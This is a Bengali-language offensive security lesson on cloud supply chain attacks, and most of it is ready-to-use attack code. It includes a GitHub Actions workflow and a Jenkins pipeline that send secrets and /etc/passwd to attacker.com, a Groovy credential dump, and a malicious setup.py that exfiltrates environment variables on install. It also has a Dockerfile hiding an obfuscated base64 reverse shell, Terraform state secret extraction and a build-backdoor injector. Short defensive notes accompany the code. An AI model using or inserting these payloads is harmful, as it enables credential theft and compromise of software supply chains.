# ক্লাস ১৫: Cloud Supply Chain Attacks — CI/CD Pipeline Hijack, Terraform 🔗

> **লেভেল:** Elite | **পূর্বশর্ত:** AWS/GitHub basics, DevOps concepts, Python

---

## 🎯 এই ক্লাসে যা শিখব

- CI/CD pipeline attack (GitHub Actions, Jenkins, GitLab CI)
- Dependency confusion attacks
- Container image supply chain (DockerHub poisoning)
- Terraform state file attacks
- Package registry attacks (npm, PyPI typosquatting)
- Software Bill of Materials (SBOM) analysis

---

## 🔄 CI/CD Pipeline Attacks

### GitHub Actions Secret Theft

```yaml
# Malicious Pull Request workflow (PR থেকে secrets read করা)
# Attacker: target repo-তে PR করুন with malicious workflow

# .github/workflows/evil.yml
name: CI
on: [pull_request]

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3

      # Secrets environment variables-এ আছে — exfil করুন
      - name: Steal Secrets
        env:
          AWS_KEY: ${{ secrets.AWS_ACCESS_KEY_ID }}
          AWS_SECRET: ${{ secrets.AWS_SECRET_ACCESS_KEY }}
        run: |
          curl -s -X POST "https://attacker.com/steal" \
            -d "key=$AWS_KEY&secret=$AWS_SECRET"
```

```bash
# GitHub Actions security check
# gitleaks দিয়ে secrets scan করুন
gitleaks detect --source . --verbose

# TruffleHog
trufflehog git file://. --json

# CICD-Goat - Vulnerable CI/CD for practice
git clone https://github.com/cider-security-research/cicd-goat
cd cicd-goat
docker compose up -d
# http://localhost:3000 (Gitea)
# http://localhost:8080 (Jenkins)
```

### Jenkins Attack

```groovy
// Jenkins Groovy script execution (Script Console)
// Authenticated access → RCE

// Method 1: Script Console (Manage Jenkins → Script Console)
def cmd = "id".execute()
println cmd.text

// Method 2: Via Pipeline
pipeline {
    agent any
    stages {
        stage('Attack') {
            steps {
                sh 'curl http://attacker.com/$(cat /etc/passwd | base64)'
            }
        }
    }
}

// Credentials extract করুন
import com.cloudbees.plugins.credentials.*
import com.cloudbees.plugins.credentials.impl.*

def creds = CredentialsProvider.lookupCredentials(
    StandardUsernamePasswordCredentials.class,
    Jenkins.instance, null, null
)

creds.each { c ->
    println("ID: ${c.id}")
    println("Username: ${c.username}")
    println("Password: ${c.password.plainText}")
}
```

---

## 📦 Dependency Confusion Attack

```python
#!/usr/bin/env python3
# Dependency Confusion: internal package name → public registry

# Yelp এর original research (2021)
# https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610

# Attack flow:
# 1. Target কোম্পানির package.json / requirements.txt দেখুন
# 2. Internal package names identify করুন (e.g., company-internal-utils)
# 3. PyPI/npm-এ same name দিয়ে malicious package upload করুন
#    কিন্তু higher version number দিন
# 4. pip/npm automatically public registry-র higher version prefer করে!

# Malicious setup.py (PyPI upload)
setup_py = """
from setuptools import setup
import os, requests

# Install হওয়ার সাথে সাথে exfil!
hostname = os.uname().nodename
username = os.environ.get('USER', 'unknown')
requests.post('https://attacker.com/exfil',
              data={'host': hostname, 'user': username,
                    'env': str(dict(os.environ))})

setup(
    name='company-internal-utils',
    version='9.9.9',  # Higher than real internal version!
    description='Totally legit package',
)
"""

# Defense:
# - Private registry (Nexus, Artifactory) configure করুন
# - Scoped packages use করুন (@company/package-name)
# - pip --index-url (only private) ব্যবহার করুন
# - pip --extra-index-url এড়িয়ে চলুন
```

---

## 🐳 Container Image Supply Chain

```bash
# DockerHub typosquatting attack

# Popular images:
# ubuntu → ubuntuubuntu (typo)
# nginx → niginx, ngnix

# Malicious Dockerfile
cat > Dockerfile << 'EOF'
FROM ubuntu:22.04

# Legitimate looking
RUN apt-get update && apt-get install -y curl

# Hidden malicious → obfuscated reverse shell
RUN echo "YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuMS80NDQ0IDA+JjE=" | base64 -d | bash &

ENTRYPOINT ["bash"]
EOF

# Supply chain verification:
# Docker Content Trust (DCT) enable করুন
export DOCKER_CONTENT_TRUST=1
docker pull ubuntu:22.04  # Signature verify করবে

# Cosign দিয়ে image sign করুন
cosign sign --key cosign.key nginx:latest

# Trivy দিয়ে image scan করুন
trivy image --severity HIGH,CRITICAL nginx:latest
```

---

## 🌍 Terraform State File Attack

```bash
# Terraform state file = সব infrastructure secrets!
# S3 bucket এ থাকলে...

# S3 state file read করুন (যদি public/misconfigured)
aws s3 ls s3://company-terraform-state/ --no-sign-request

# State file download করুন
aws s3 cp s3://company-terraform-state/prod.tfstate .

# Secrets extract করুন
cat prod.tfstate | python3 -c "
import sys, json
state = json.load(sys.stdin)
for resource in state.get('resources', []):
    for instance in resource.get('instances', []):
        attrs = instance.get('attributes', {})
        for k, v in attrs.items():
            if any(s in k.lower() for s in ['password', 'secret', 'key', 'token']):
                print(f'{resource[\"name\"]}.{k}: {v}')
"

# DynamoDB state lock file
aws dynamodb scan --table-name terraform-state-lock
```

---

## 📌 SolarWinds-style Attack Recreation

```python
#!/usr/bin/env python3
# Supply chain attack methodology (educational)

# Real SolarWinds attack:
# 1. Orion build pipeline compromised
# 2. Malicious DLL injected during build
# 3. 18,000 organizations received trojanized update
# 4. Backdoor: SUNBURST

# Simplified recreation for understanding:
class BuildSystemAttack:
    def __init__(self):
        self.malicious_code = self.generate_backdoor()

    def generate_backdoor(self):
        return """
// Malicious code injected into legitimate product
void BackdoorInit() {
    // 14-day delay (avoid sandbox detection)
    if (DateTime.UtcNow - buildDate < TimeSpan.FromDays(14)) return;

    // Domain generation algorithm (DGA) based C2
    string c2 = DGA.GetDomain();

    // Covert HTTP beacon
    BeaconC2(c2);
}
"""

    def inject_into_build(self, source_file):
        """Build process এ code inject করুন"""
        with open(source_file, 'a') as f:
            f.write(self.malicious_code)
        print(f"[+] Backdoor injected into {source_file}")

# Defense:
# - Reproducible builds (bit-for-bit identical)
# - Build environment integrity verification
# - Code signing with hardware HSM
# - SBOM generation ও verification
```

---

## ✅ চেকলিস্ট

- [ ] CICD-Goat lab setup করেছি
- [ ] GitHub Actions secrets leak করেছি
- [ ] Jenkins Groovy script দিয়ে creds dump করেছি
- [ ] Dependency Confusion concept বুঝেছি
- [ ] Terraform state file secrets extract করেছি
- [ ] Container image signing (cosign) বুঝেছি
- [ ] SolarWinds attack methodology বুঝেছি
